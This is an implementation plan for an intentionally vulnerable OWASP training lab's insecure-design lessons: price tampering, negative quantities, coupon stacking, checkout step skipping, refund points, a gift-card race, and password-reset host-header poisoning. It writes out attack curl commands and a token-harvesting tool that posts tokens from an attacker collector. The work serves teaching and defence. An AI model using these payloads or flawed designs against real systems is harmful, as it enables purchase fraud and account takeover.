# A04 Insecure Design implementation plan

> **For agentic workers:** REQUIRED SUB-SKILL: Use superpowers:subagent-driven-development (recommended) or superpowers:executing-plans to implement this plan task-by-task. Steps use checkbox (`- [ ]`) syntax for tracking.

**Goal:** A04 goes live with seven lessons. In each one, a Nordvik feature works for honest customers and breaks
when someone uses it in an order or an amount its designer never pictured: a checkout that charges the price the
browser posts, a basket that takes a negative quantity, a coupon that can be applied again and again, a confirm step
that never asks whether the payment happened, Club points that survive a refund, a gift card spent twice at once,
and a reset mail whose link points wherever the request says. Every lesson has Vulnerable, Naive and Fixed modes and
a five-step lesson in `content/A04/`, stack tests and a browser row, and lands on the shop's or the portal's own page.

**Architecture:**
- **Spikes first (Task 1)**: the race's determinism, the reset-poisoning path end to end, and the smaller
  uncertainties (MySQL collation, a named submit button on the stage, negative Club grants).
- **Shared plumbing (Task 2)**: one A04 module in the shop (`targets/shop/src/a04/`: the lessons' catalogue,
  orders, Orders and order pages, a lesson storefront) and the `nordvik_a04` schema, plus the test harness.
- **Lessons (Tasks 3–9)**, simplest first: five Victim-pane lessons on the shop, then the race (terminal, then
  Victim), then the portal's reset poisoning, which adds one victim-bot action and widens Fjordpost Mail's links.
- **Task 10** runs every lesson's payloads against every Fixed mode; **Task 11** is docs, standards, screenshots and
  the whole suite.
- **No new service, no new port, no gateway change, no new network, no new capability, no profile.** Everything
  lives in the shop, the portal, Fjordpost Mail, the victim bot and the attacker box as they are.

**Tech Stack:** Express 5 on Node 24 (shop, portal, mail, victim; TypeScript run natively, erasable syntax only),
MySQL 8 (`nordvik_a04`), MongoDB 8 (the Club's `points_grants`, A02's ledger), Postgres (the portal's
`reset_tokens`), Playwright/Chromium (victim bot, browser tests), Python 3 standard library (attacker tool), curl
on the Kali attacker box, `node:test` stack and unit tests.

**Spec:**
- [the A04 design](../specs/2026-12-06-a04-insecure-design-design.md), binding: the seven lessons, real landings,
  a deterministic race, host-header poisoning around the gateway, A02's Club ledger, no new services, per-mode
  state, the safety fallback;
- [the main design](../specs/2026-11-27-owasptop10-design.md): the A04 catalogue, Testing, containment;
- docs/backlog.md's A04 planning note (R10 there): no repeat of A07's reset token and code limits, or A02's share
  link and password storage;
- model plans: [A08](2026-12-03-a08-integrity.md) (shape, rulings, the shop's per-mode order pages) and
  [A06](2026-12-03-a06-components.md).

**Lessons (id → system, the flaw (Vulnerable → Naive → Fixed), lesson file, `order`).**

| # | id | system | Vulnerable → Naive → Fixed | lesson (`content/A04/…`) | order |
|---|---|---|---|---|---|
| 1 | `client-trusted-price` | shop | charges the posted `price` → prices lines from the catalogue but charges the posted `total` → posts neither, the server prices and charges | `price-integrity/client-trusted-price.md` | 10 |
| 2 | `negative-quantity` | shop | any whole-number quantity → refuses an order whose total is below 0 → each quantity 0 to 10 | `price-integrity/negative-quantity.md` | 20 |
| 3 | `coupon-stacking` | shop | a coupon is applied once per request → once per spelling (case-sensitive key over a case-insensitive lookup) → once per coupon id | `promotions/coupon-stacking.md` | 30 |
| 4 | `checkout-step-skip` | shop | `checkout/confirm` places the pending order → only with `?status=paid` from Fjordpay's return URL → only when the shop's own payment record for that order is captured for its amount | `workflow/checkout-step-skip.md` | 40 |
| 5 | `points-after-refund` | shop + Club | a refund never takes the points back → only a refund to the card does; store credit keeps them → every refund reverses the order's points | `loyalty/points-after-refund.md` | 50 |
| 6 | `gift-card-race` | shop | balance read, 600 ms fraud screening, balance written → plus a per-session "payment in progress" lock → one conditional `UPDATE … WHERE balance >= ?` before the screening | `race-conditions/gift-card-race.md` | 60 |
| 7 | `reset-host-poisoning` | portal + Fjordpost Mail + victim bot | the reset link's origin is `X-Forwarded-Host` (else `Host`) → the header only if it starts with the portal's host → `PORTAL_ORIGIN` from configuration | `reset-links/host-header-poisoning.md` | 70 |

**What each lesson ends on.**

| id | Vulnerable lands on | Naive: the plain attack refused visibly, then | Fixed |
|---|---|---|---|
| `client-trusted-price` | Anna's Orders: "Wool blanket, fjord blue × 1 · 1 kr", charged 1 kr (Victim) | the `price=1` order is charged 1 290 kr; with `total=1` added, charged 1 kr | both charged 1 290 kr; the page's own form charges 1 290 kr |
| `negative-quantity` | the confirmation: blanket 1 × 1 290, coffee pot −4 × 379 = −1 516, "Total −226 kr · we refund 226 kr to your card" (Victim) | `-4` answers "The order total can't be negative."; `-3` places an order of 153 kr | `-3` answers "Quantities are 0 to 10."; quantity 2 orders normally |
| `coupon-stacking` | the basket: `WELCOME-300` four times, "Total 90 kr" (Victim) | the second `WELCOME-300` answers "WELCOME-300 is already applied."; `welcome-300`, `Welcome-300`, `wELCOME-300` each take 300 kr more: 90 kr | `welcome-300` answers "This coupon is already applied."; one `WELCOME-300` still takes 300 kr |
| `checkout-step-skip` | `checkout/confirm`: "Thank you! Order #… is placed", Orders "Placed · Paid by card" with no payment (Victim) | `checkout/confirm` answers "Your payment was not completed."; `?status=paid` places it | `?status=paid` answers "We haven't received your payment yet."; paying with `4111 1111 1111 1111` places it |
| `points-after-refund` | the Club: "Refunded 1 290 kr to your card" and 5 410 points, Silver (Victim) | a refund to the card says "1 290 Club points were taken back" (4 120); a refund as store credit keeps them: 5 410 points and 1 290 kr credit | store credit too: 4 120 points, 1 290 kr credit, "1 290 Club points were taken back" |
| `gift-card-race` | the gift card page: balance 51 kr, two "−449 kr · order #…" lines from a 500 kr card, two orders (Victim) | one jar: `303` and `409 A payment is already in progress.`; two jars: two `303`, balance 51 kr | two jars: one `303`, one `402 The gift card balance is too low.`; balance 51 kr, one order |
| `reset-host-poisoning` | Erik's mail links to `http://127.0.0.1:8091/oob/vulnerable/…`; the bot's click lands the token on Callbacks · vulnerable; `reset-loot.py` sets his password; signed in as Erik: "Welcome back, Erik Lund" (Victim) | the plain header gives Erik a genuine link; `127.0.0.1:8082@127.0.0.1:8091/oob/naive` passes the check and his newest mail links there | Erik's mail holds the genuine `http://127.0.0.1:8082/v/reset-host-poisoning/fixed/reset/choose?token=…` only |

**People.** As in A01–A08: on the shop the attacker is the customer `anna.berg` (`midsommar-pole-7`) in her own
browser; in the reset lesson the Victim pane is Erik's own browser (`erik.lund`: portal `lingonberry-2021`,
Fjordpost Mail `kanelbulle-88`) and the attacker is outside.

---

## Global Constraints

Every task's requirements include this section.

**Rulings** (the owner said "go with your recommendations"). Format: `Ruling: <decision> — <why> — <cost if
wrong>`. None of them widens containment.

- **R1.** Ruling: **the seven lessons above, in that order.** "Unlimited OTP attempts" stays dropped (the design).
  Why: the five shop lessons that play entirely in the Victim pane come first, each one adding a single idea to the
  one before (who sets the price, which numbers are allowed, how often a rule applies, which step is skipped, which
  action is never undone); then the race, which needs the terminal's timing; then the portal lesson, which needs
  mail, the victim bot and the collector. Cost if wrong: only `order:` values.
- **R2.** Ruling: **one shared A04 module in the shop, `targets/shop/src/a04/`, and its own schema `nordvik_a04`**
  (like A02's `nordvik_a02`, A06's and A08's), so A03's UNION lesson's table list (`database()` = `nordvik`) is
  unchanged. Tables (each row carries `scope = '<variant>/<mode>'`):
  - `a04_orders (id INT AUTO_INCREMENT PRIMARY KEY, scope, customer, charged INT, status VARCHAR(24), payment
    VARCHAR(24), points INT NOT NULL DEFAULT 0, created DATETIME)`, `AUTO_INCREMENT = 5001`;
  - `a04_order_lines (order_id, slug, name, qty INT, unit_price INT)`;
  - `a04_coupons (id INT PRIMARY KEY, code VARCHAR(32), amount INT)` seeded `(1, 'WELCOME-300', 300)`, default
    collation (case-insensitive, spike 1.3);
  - `a04_basket_coupons (scope, customer, coupon_id, apply_key VARBINARY(64), PRIMARY KEY (scope, customer,
    apply_key))`;
  - `a04_payments (scope, order_id, amount, status)` (checkout-step-skip);
  - `a04_giftcards (scope, code, customer, balance, PRIMARY KEY (scope, code))` seeded `GC-2611-7305`, `anna.berg`,
    500 per mode; `a04_giftcard_history (scope, code, delta, order_id, at)` seeded `+500 · loaded`;
  - `a04_store_credit (scope, customer, amount, PRIMARY KEY (scope, customer))`.

  The lessons never add rows to `products`; they read it by name. **The design's "jacket" becomes the wool
  blanket** (`Wool blanket, fjord blue`, 1 290 kr): `products` is shared with A03's listings, and the blanket is
  already the shop's flagship. Why: one schema, one reset, the A08 precedent. Cost if wrong: none.
- **R3.** Ruling: **each lesson's basket is a constant in its variant folder** (the blanket; the blanket and the
  enamel coffee pot; the mittens for the gift card), and placing an order never empties it. Only the coupons applied
  to it are stored (cleared when an order is placed). Why: a presenter can run a Demo part again without a cart
  feature that teaches nothing; the room sees "your basket", not a cart builder. Cost if wrong: a later lesson that
  needs a real cart adds one.
- **R4.** Ruling: **`client-trusted-price`.** The checkout form (`checkout`) posts hidden `item`, `qty`, `price`
  and, in Naive and Fixed's page too, `total`. Each mode file exports
  `chargeFor(form: PriceForm, item: CatalogueItem): Charge | { error: string }`, with
  `PriceForm = { qty: number; price?: number; total?: number }` and `Charge = { unitPrice: number; charged: number }`:
  - **Vulnerable:** `unitPrice = form.price`, `charged = form.price * form.qty`;
  - **Naive:** `unitPrice = item.price`, `charged = form.total`; a missing `total` is "Your basket changed. Check
    it and try again." The team fixed the field the pentest named; the total the page computed is still the
    browser's;
  - **Fixed:** `unitPrice = item.price`, `charged = item.price * form.qty`; the page posts neither.

  The plumbing (outside the diff) parses `qty` 1..10 and `price`/`total` as whole numbers 0..1 000 000, else the
  same "basket changed" answer. Why: the oldest business-logic flaw, and the Naive is the realistic "fixed what the
  report named". Cost if wrong: none.
- **R5.** Ruling: **`negative-quantity` plays entirely in the Victim pane.** The basket page (`basket`) lists the
  blanket and the coffee pot with text fields `qty-blanket` and `qty-pot` (`inputmode="numeric"`, `QUIET`) and a
  "Place order" button. The plumbing reads each quantity as a whole number −999..999 (`/^-?\d{1,3}$/`, else "Enter
  a whole number."); lines with 0 are dropped. Each mode exports `checkQuantities(lines: Line[]): string | null`
  (an error, or null to place the order):
  - **Vulnerable:** `null`;
  - **Naive:** "The order total can't be negative." when the total is below 0. It stops −4 (−226 kr), and −3 still
    gives 153 kr;
  - **Fixed:** "Quantities are 0 to 10." unless every quantity is 0..10.

  A negative total is shown as the confirmation's "we refund N kr to your card". Why: the attack is typing one
  number, so the stage stays in the Victim pane; Naive's "the order total can't be negative" is the
  half-measure that treats the symptom. Cost if wrong: none.
- **R6.** Ruling: **`coupon-stacking`: the key a coupon is applied under is the mode's decision**, and the database
  enforces it. The plumbing looks the typed code up (`SELECT id, amount FROM a04_coupons WHERE code = ?`, case-
  insensitive by the default collation), then `INSERT INTO a04_basket_coupons (…, apply_key)`; a duplicate key
  answers 409 "`<typed>` is already applied." (Naive) or "This coupon is already applied." (Fixed). Each mode
  exports `couponKey(typed: string, coupon: Coupon): string`:
  - **Vulnerable:** `randomUUID()`, so every request is a new application ("checked per request");
  - **Naive:** `typed`, compared as bytes (`VARBINARY`), while the lookup ignores case, so `welcome-300` is a second
    application of the same coupon;
  - **Fixed:** `` `coupon:${coupon.id}` ``.

  The plumbing caps a basket at 10 coupons (lab bound, outside the diff). Why: a one-line diff that teaches
  "identify the thing, not its spelling", and a unique key instead of a check-then-insert means Fixed has no race
  of its own. Cost if wrong: spike 1.3 shows the collation case-sensitive; then Naive's lookup uses
  `UPPER(code) = UPPER(?)` explicitly and the lesson says so.
- **R7.** Ruling: **`checkout-step-skip`.** `checkout/pay` (GET) shows Fjordpay's payment page for the basket,
  creating the customer's pending order once (`status = 'pending'`); `POST checkout/pay` with a `cardnumber` that
  passes Luhn (`luhn` from A08's `script-without-sri/checkout.ts`) records `a04_payments (…, amount, 'captured')`
  and 303s to `checkout/confirm?status=paid`. `checkout/confirm` (GET) takes the customer's newest pending order and
  asks the mode `confirmPayment(req: Request, order: PendingOrder, payments: Payments): Promise<boolean>`
  (`Payments.captured(orderId: number, amount: number): Promise<boolean>`):
  - **Vulnerable:** `true` (the flow "always" gets here through the payment page);
  - **Naive:** `req.query.status === "paid"`, the flag in Fjordpay's return URL;
  - **Fixed:** `payments.captured(order.id, order.charged)`.

  True: the order becomes `placed`, payment `card`, and the page says "Thank you! Order #N is placed." False:
  "Your payment was not completed." (Naive) or "We haven't received your payment yet." (Fixed), and the order stays
  pending. Why: the return-URL flag is the classic half-measure, and the attack is a link in the Victim pane. Cost if
  wrong: none.
- **R8.** Ruling: **`points-after-refund` uses A02's ledger** (`club-ledger.ts`), scope
  `points-after-refund/<mode>`, which gains `revokePoints(club, scope, member, points, reason)`: a negative grant,
  bounded like `grantPoints` and counted in `MAX_GRANTS_PER_MEMBER`. The lesson's landing is `club`: Anna's points
  and tier (`pointsOf`), her store credit, the notice of the last action, and "Members' pick: Wool blanket" with a
  `qty` field and "Buy now" (paid with her saved card, 1 point per krona, stored in `a04_orders.points`). The buy
  303s to `orders/<id>`, which has a return form: `reason` (text) and two buttons, `card` ("Refund to my card") and
  `credit` ("Refund as store credit"). A refund changes the order's status from `placed` to `refunded` in one
  conditional `UPDATE` (so it happens once), then calls the mode, then 303s to `club` with its notice. Each mode
  exports `onRefund(order: RefundedOrder, to: "card" | "credit", points: ClubPoints): Promise<void>` with
  `ClubPoints.revoke(points: number, reason: string): Promise<void>`:
  - **Vulnerable:** nothing;
  - **Naive:** `if (to === "card") await points.revoke(order.points, …)`: store credit "stays with us", so the team
    saw nothing to reverse;
  - **Fixed:** always `await points.revoke(order.points, …)`.

  Why: Club points are A02's real ledger; the store-credit branch is the realistic gap; every step is a typed field
  and a named button, so the stage plays it (spike 1.4). Cost if wrong: none.
- **R9.** Ruling: **`gift-card-race`: a 600 ms fraud screening between the check and the debit, and one `curl
  --parallel` fence.** `giftcard` shows card `GC-2611-7305`'s balance, its history and a "Buy with your gift card:
  Knitted mittens, grey · 449 kr" form (`giftcard` text field). `POST buy` (`item=mittens&giftcard=<code>`) calls the
  mode, then, on success, places the order (paid by gift card), writes the history line (`delta = −449`) and 303s
  to `giftcard?order=<id>`. The plumbing's `screenOrder()` is Fjordpay's fraud screening, which answers in
  `SCREEN_MS = 600` (a constant in `a04/screening.ts`, outside the diff; the What says the provider call takes about
  half a second). Each mode exports
  `payWithGiftCard(cards: GiftCards, code: string, amount: number, session: string, screen: () => Promise<void>): Promise<Paid>`,
  with `Paid = { ok: true } | { ok: false; status: number; message: string }` and `GiftCards = { balance(code):
  Promise<number | undefined>; setBalance(code, n): Promise<void>; debitIfEnough(code, amount): Promise<boolean>;
  credit(code, amount): Promise<void> }`:
  - **Vulnerable:** read the balance, refuse if too low (402 "The gift card balance is too low."), `await screen()`,
    `setBalance(code, balance - amount)`. Two requests both read 500 and both write 51: two orders, the history
    two −449 lines, the balance 51;
  - **Naive:** the same inside a per-session lock (an in-memory `Set` of `session`, released in `finally`; held: 409
    "A payment is already in progress."): the double-click fix. Two sessions, two jars, race as before;
  - **Fixed:** `debitIfEnough` (`UPDATE … SET balance = balance - ? WHERE scope = ? AND code = ? AND balance >= ?`,
    affected rows 1) before the screening, `credit` back if the screening throws.

  The fence: `curl -s -Z -b ~/<mode>.jar -d 'item=mittens&giftcard=GC-2611-7305' -w '%{http_code}
  %{redirect_url}\n' -o /dev/null -o /dev/null 'http://10.68.0.11:3000/v/gift-card-race/<mode>/buy?try=[1-2]'` (the
  exact form is spike 1.1's). Why: the design asks for a double spend every time; a 600 ms window against two
  requests curl starts in the same millisecond is not a matter of luck, and a lost update (51, not −398) is the
  realistic outcome a shop's books show. Cost if wrong: spike 1.1 measures fewer than 50/50; then `SCREEN_MS` grows
  to 1 000 ms, and if that still misses, the lesson pauses (R17).
- **R10.** Ruling: **`reset-host-poisoning` reuses A07's reset plumbing with a strong token**, so the only flaw is
  where the link points (backlog R10: no repeat of A07's token lessons). `resetLinkRouter(deps, tokens, link?)` in
  `predictable-reset-token/reset-link.ts` gains an optional third argument `LinkOrigin = (req: Request) => string`,
  defaulting to `() => PORTAL_ORIGIN` (A07's mails are byte-identical; its tests stay green). The A04 variant passes
  A07 Fixed's token strategy (32 random bytes, SHA-256 stored) and its mode's `linkOrigin`:
  - **Vulnerable:** `` `http://${req.get("x-forwarded-host") ?? req.get("host")}` ``;
  - **Naive:** the same value, used only when it `startsWith(new URL(PORTAL_ORIGIN).host)`, else `PORTAL_ORIGIN`.
    `127.0.0.1:8082@127.0.0.1:8091/oob/naive` starts with the portal's host, and in a URL everything before `@` is a
    user name;
  - **Fixed:** `PORTAL_ORIGIN`, configuration only.

  The attack goes from the attacker box to `10.68.0.12:3000` (the gateway refuses any other `Host`, and the design
  says so). The header carries the collector's `/oob/<mode>` prefix because the collector's Callbacks page lists
  only paths under it; the What says the attacker's own server logs every path, and this one logs those. Why: the
  design's choice; the `startsWith` check is the open-redirect-style half-measure developers write, and the
  poisoned link in Erik's mail looks like the portal's. Cost if wrong: spike 1.2 shows Chromium refusing to follow
  a link with a user name; then Naive becomes "checks `X-Forwarded-Host` against the allowlist, but the link helper
  prefers `Forwarded: host=` when present" (RFC 7239), and the bypass fence sends that header instead.
- **R11.** Ruling: **one new victim-bot action, `erik-opens-reset-mail`** (`target: "portal"`, `path: null`,
  label "Erik opens Nordvik's reset mail and clicks its link"). The bot signs in to Fjordpost Mail as Erik at
  `http://127.0.0.1:<MAIL_PORT>/login?address=erik.lund@nordvik.example` (a new loopback forwarder `MAIL_PORT` →
  `10.68.0.15:8025`, so the mail service's `Origin` check sees its own public origin), opens the newest "Reset your
  Nordvik password" message whose text names `/v/<variant>/<mode>/reset/choose`, clicks its link (a real
  `click()`), waits for the load and logs the final URL. No such mail: `ok: false`, "no reset mail for this mode".
  Why: the design names this step; a click in the real mail page is honest. Cost if wrong: none (the victim is on
  `nordvik` already; the forwarder listens on 127.0.0.1 only).
- **R12.** Ruling: **Fjordpost Mail links every `http://` and `https://` URL** in a message, not only the portal's
  (`linkify`: `https?://[^\s<>"']{1,2000}`, the `href` the matched text, escaped by the `html` tag), as a real mail
  client does. A poisoned link must look like a link. The presenter's Victim frame can't follow a collector link
  (the gateway's `frame-ancestors 'none'` on `/oob/`), and the stage never clicks a link, so only the bot follows
  it; docs/backlog.md records that a presenter's manual click shows the browser's refusal. Cost if wrong: none.
- **R13.** Ruling: **one attacker tool, `attacker/tools/reset-loot.py <mode> <new password>`** (at most 15 lines,
  A07's rule, over `portal_reset.py`, whose `PORTAL` becomes a function of the variant, A07's tools unchanged). It
  reads `http://10.68.0.20:8000/log.txt` (the attacker's own collector), takes the newest
  `/oob/<mode>/v/reset-host-poisoning/<mode>/reset/choose?token=<64 hex>`, posts it with the new password to
  `http://portal:3000/v/reset-host-poisoning/<mode>/reset/choose`, and prints `token <first 8>… → Your password has
  been changed.` or one line why not. Why: a fence can't carry a token that arrives at run time; A07's tools set the
  precedent. Cost if wrong: none.
- **R14.** Ruling: **terminal sign-ins on the shop are one `curl -c` fence**:
  `curl -s -o /dev/null -c ~/<mode>.jar -d 'customer=anna.berg&secret=midsommar-pole-7' http://10.68.0.11:3000/v/<id>/<mode>/login`.
  No shop-login tool. Why: it is what the room would type, and it is one fence either way. Cost if wrong: none.
- **R15.** Ruling: `cwe` per lesson: CWE-472, CWE-1284, CWE-837, CWE-841, CWE-840, CWE-362, CWE-640.
  `points-after-refund`'s CWE-840 is a category (MITRE has no base weakness for "a compensating action never
  runs"); its Recap says so and also names CWE-841. Cheat sheets, each checked while writing (a missing one falls
  back to the Input Validation Cheat Sheet and the task says so): Input Validation (price, quantity), Abuse Case
  (coupon, points), Transaction Authorization (checkout step), the OWASP Testing Guide's race-condition and
  business-logic pages where no cheat sheet fits (race), Forgot Password (reset; it names the Host header). Cost if
  wrong: front matter.
- **R16.** Ruling: no version bump; the owner numbers releases. `demo-budget`'s lesson count goes up by one per
  lesson task (75 → 82). `test/unit/lesson-quotes.test.ts` adds `const A04 = ["price-integrity", "promotions",
  "workflow", "loyalty", "race-conditions", "reset-links"]` and its "the six the plan names" test.
- **R17.** Ruling: **a lesson whose content a safety check refuses while it is being built, or whose spike fails
  with no fallback, pauses**: its task stops, docs/backlog.md gets an entry under "A04 lessons paused for the owner's
  decision" (what was refused or measured, what exists), and the other lessons go on. Nothing is reworded to get
  past a check. Task 10's matrix and Task 11's counts cover only the lessons that exist. Cost if wrong: none.
- **R18.** Ruling: **the stack lock** (CLAUDE.md, unchanged): `mkdir
  /Users/zeta/Desktop/code/OWASPtop10/.superpowers/stack.lock` with `owner` inside, `rm -rf` when done or failed;
  wait while it or any `.superpowers/sdd/*/stack.lock` exists. Build from this worktree with `--force-recreate`, and
  say afterwards that the shared stack runs a04's images. `nordvik_a04` exists only after MySQL's init runs again:
  recreate `mysql` with the shop. Cost if wrong: two sessions' tests break each other.

**Containment (unchanged invariants; no task widens them):**
- No new service, published port, network, `cap_add`, profile or gateway change; the presenter's CSP is unchanged.
- The victim bot gains one loopback forwarder (`127.0.0.1:<MAIL_PORT>` → `10.68.0.15:8025`) and the env `MAIL_PORT`;
  it was already on `nordvik`, where it can reach the mail service directly.
- The reset-poisoning attack reaches the portal's `nordvik` address from the attacker box, as A07's and A08's do.

**Fake secrets:** none new. Gift card `GC-2611-7305` and coupon `WELCOME-300` are shop data, not secrets. The new
password the lesson chooses for Erik (`taken-over-4`) is a demo value.

**Vulnerable-on-purpose marking:** each vulnerable and naive mode file starts with
`// VULNERABLE ON PURPOSE: A04 <id>`; the next line names the flaw and, for Naive, the bypass. Vulnerable lines
carry `nosemgrep`, with the real rule id where Semgrep reports one (`--disable-nosem`). `.claude-standards` gets an
"A04" heading under "Intentional vulnerabilities". The shared `a04/` module, the plumbing files and every Fixed are
ordinary safe code and stay scanned.

**Lesson format** (CLAUDE.md is the reference):
- Front matter: `category: A04`, `target`, `entry`, `modes: vulnerable, naive, fixed`, `order`, `cwe`, `severity`,
  `severity_reason`, `cheatsheet`, `source`; `guide-<n>-field` on every `victim` fence (`-submit` where it posts);
  **`guide-<n>-why` on every step** (at most 300 characters); `copy:` where sign-ins come first.
- Exactly `## What`, `## Demo`, `## Why`, `## Fix`, `## Recap`; the Demo's `**1. Vulnerable.**`, `**2. Naive
  fix.**`, `**3. Fixed.**`, and the Vulnerable part runs to its landing on its own (the stage plays only it).
- Why quotes the flawed line byte for byte (`ts` fences, checked by `lesson-quotes`); Fix centres on the mode diff.
- R1 budget: at most 18 fences and 10 distinct per Demo.

| id | `target` | `entry` | `severity` | `severity_reason` | `source` |
|---|---|---|---|---|---|
| `client-trusted-price` | shop | `login` | 4 | Any customer buys anything for one krona by editing the price the page posts | `shop/src/variants/client-trusted-price` |
| `negative-quantity` | shop | `login` | 4 | Any customer makes one line of an order pay for another, down to a refund | `shop/src/variants/negative-quantity` |
| `coupon-stacking` | shop | `login` | 4 | Any customer cuts an order to almost nothing with one single-use coupon | `shop/src/variants/coupon-stacking` |
| `checkout-step-skip` | shop | `login` | 4 | Any customer places paid orders without paying | `shop/src/variants/checkout-step-skip` |
| `points-after-refund` | shop | `login` | 3 | Any customer collects loyalty points for purchases they return | `shop/src/variants/points-after-refund` |
| `gift-card-race` | shop | `login` | 3 | Any customer spends one gift card's balance twice | `shop/src/variants/gift-card-race` |
| `reset-host-poisoning` | portal | `reset` | 4 | One click on a genuine Nordvik email hands the customer's account to the attacker | `portal/src/variants/reset-host-poisoning` |

**Tests (names, places, rules):**
- Stack: `test/stack/a04-<id>.test.ts` and `a04-fixed-matrix.test.ts`. Unit: `test/unit/shop-a04.test.ts`,
  `mail-linkify.test.ts`, `club-ledger.test.ts` (extended or created), `attacker-tools.test.ts` (extended),
  `victim-actions.test.ts` (or the existing file that tests `parseVictimCommand`). Browser: one table,
  `test/browser/a04-insecure-design.spec.ts`.
- Each stack file: `beforeEach(resetA04Shop)` or `beforeEach(resetA04Portal)`, `afterEach(closeTraceCursors)`, one
  file at a time; fences picked with `demoFence(lesson, where, match)`; terminal fences through `inAttacker` with a
  10 s bound.
- **No fake demos:** Vulnerable lands; on Naive the plain attack is refused and the bypass lands; Fixed refuses both
  while the honest use works. Failing test first.

**It has to feel real / fits the pane:** new pages are the shop's or portal's own layout, light only, `frame.js` and
`data-presenter-origin`, no inline scripts, `autocomplete="off"`, `QUIET` inputs, "Customer name" labels, card
number field `cardnumber` (text, `QUIET`). Every landing fits the Victim pane at 1280×800 and 1920×950 without
scrolling (the browser rows assert it, as A03's table does). Money is written as the shop writes it (`sek()`:
`1 290 kr`, `−226 kr`).

---

## Review Focus

Every lesson review first asks the owner's three questions (memory "demo priorities"): is it **realistic**,
**simple** and **visual**? Then these five, most likely to bite first:

1. **Presenting a lesson twice without a Reset.** The gift card is at 51 kr after one run, the basket already holds
   four coupons, the Club already shows 5 410 points, Erik's password is already `taken-over-4`. Expected: the
   lesson's What ends with "Reset before presenting this again" where state stays, the stage's "Reset and replay"
   restores the seed, and after `resetA04Shop`/`resetA04Portal` each Vulnerable landing holds again. Owner: each
   lesson task's stack file has a test "lands, Reset, lands again".
2. **The race on a busy machine.** CI and a projector laptop are slower than the spike's machine; curl's two
   requests may arrive further apart, and the shop's pool may queue. Expected: the double spend still shows on
   Vulnerable and on Naive with two jars, and never on Fixed. Owner: Task 8 runs the fence 50 times per mode while a
   second loop of 20 plain shop page loads runs alongside, and asserts 50/50 and 0/50.
3. **A Fixed that breaks the honest customer.** Owner: each lesson task's Fixed test does the honest flow: the
   page's own checkout charges 1 290 kr; quantity 2 orders; one coupon applies; paying by card places the order; a
   refund to the card still reverses points and refunds; one gift card purchase works and a screening failure
   credits the card back (test hook `POST /__test/a04/screening-fails`, loopback only, like A08's sign hook); Erik's
   own reset link works and changes his password.
4. **The reset plumbing change leaking into A07.** Owner: Task 9. `predictable-reset-token`'s mails are unchanged
   (its stack file stays green), the A04 Vulnerable reset through the gateway (Host `127.0.0.1:8082`, no
   `X-Forwarded-Host`) mails the correct portal link, and `linkify` links nothing that isn't `http(s)://` (no
   `javascript:`, no quote or `<` inside an `href`).
5. **Per-mode and per-session state leaking.** Owner: Task 2 and each lesson. A Vulnerable order or coupon never
   shows in Naive or Fixed; Naive's in-memory lock is released when the screening or the database throws (a test
   with the screening hook); Club grants for `points-after-refund/<mode>` never change `key-in-bundle`'s points.

---

### Task 1: Spikes for what is uncertain

**Files:** none committed but what the spikes settle (the fence forms go into the lesson tasks). Record results in
the ledger `.superpowers/sdd/2026-12-06-a04/spikes.md` in the main checkout (uncommitted).

- [ ] **Step 1: Spikes**, on throwaway code paths or a scratch branch, under the stack lock (R18) where they touch
  the stack:
  1. **The race (R9).** A scratch route on the shop with Vulnerable's read, `setTimeout(600)`, write, and Fixed's
     conditional `UPDATE`; Naive's per-session `Set`. From the attacker box, with Kali's curl:
     - record `curl --version`; confirm `-Z` with a `[1-2]` glob and two `-o /dev/null` prints two `-w` lines, and
       that `--next` gives each half its own `-b` jar (Naive's bypass);
     - measure the two requests' arrival gap at the shop (trace timestamps) over 50 runs;
     - **pass:** Vulnerable 50/50 double spends; Naive with one jar 50/50 one `409`; Naive with two jars 50/50 double
       spends; Fixed 0/50, each time one `402`. Repeat with 20 plain page loads in a parallel loop. Below 50/50, try
       1 000 ms, then R17.
  2. **The reset path (R10–R13).**
     - From the attacker box, `curl -H 'X-Forwarded-Host: 127.0.0.1:8091/oob/vulnerable' -d customer=erik.lund
       http://10.68.0.12:3000/<a scratch reset route>`: the header reaches `req.get()` unchanged (nothing in the
       portal's middleware strips it);
     - Fjordpost Mail with the widened `linkify` shows the link; in a Playwright Chromium on the victim image,
       signed in through the `MAIL_PORT` forwarder (the mail service accepts the `Origin`), a real click on
       `http://127.0.0.1:8082@127.0.0.1:8091/oob/naive/v/…/reset/choose?token=<64 hex>` navigates to the collector
       (record any credentials prompt or block), and the collector logs the path with its query;
     - the logged path is at most `MAX_OOB_VALUE` (200) characters and Callbacks · naive shows it in one row that
       fits the Victim pane;
     - **pass:** all of the above; else R10's `Forwarded: host=` fallback.
  3. **MySQL collation (R6).** In the shop's MySQL, a table created in `nordvik_a04` with the defaults matches
     `WHERE code = 'welcome-300'` for `WELCOME-300`, and a `VARBINARY(64)` primary key part refuses `WELCOME-300`
     twice and takes `welcome-300`.
  4. **The stage (R5, R8).** In the guided stage on a scratch page: `nordvik:fill` types `-4` into a `qty-pot` text
     field with `inputmode="numeric"`, and `guide-<n>-submit: credit` presses the button named `credit` in a form
     with two named submit buttons.
  5. **Negative Club grants (R8).** `pointsOf` sums a negative `points_grants` document; the tier drops back.
- [ ] **Step 2:** Write each lesson's settled fence form and timing into the ledger. If a spike fails with no
  fallback, apply R17 to that lesson and report it before Task 2.
- [ ] **Step 3:** No commit (nothing in the repo changes); delete the scratch branch.

### Task 2: The shop's A04 module, the schema and the harness

**Files:**
- Create `targets/shop/src/a04/`:
  - `catalogue.ts`: `A04_ITEMS = { "wool-blanket": "Wool blanket, fjord blue", "coffee-pot": "Enamel coffee pot",
    mittens: "Knitted mittens, grey" }`; `itemOf(db, slug): Promise<CatalogueItem | undefined>` (`{ slug, name,
    price }`, price from `products.price_sek` by name);
  - `orders.ts`: `placeOrder(db, scope, o: NewOrder): Promise<number>` (order and lines in one transaction),
    `ordersOf(db, scope, customer)`, `orderOf(db, scope, customer, id)`, and the views `ordersPage(nav, orders)` and
    `orderPage(nav, order, extra?: Safe)`; statuses `placed` "Placed", `pending` "Awaiting payment", `refunded`
    "Refunded"; payments `card` "Paid by card", `giftcard` "Paid with gift card", `none` "Not paid";
  - `shop.ts`: `a04Storefront(deps, opts: { links; landing }): Storefront & { scope: string }`, which mounts
    `orders` and `orders/:id` (the customer's own only; another's id is the shop's 404);
  - `screening.ts`: `SCREEN_MS = 600`, `screenOrder(): Promise<void>`, and the loopback-only test hook state
    (R9, Review Focus 3).
- Modify `targets/shop/db/init.sql` (R2's schema, grants `SELECT, INSERT, UPDATE, DELETE ON nordvik_a04.*`),
  `targets/shop/src/server.ts` (the screening hook, gated like A08's sign hook), `test/stack/helpers.ts`,
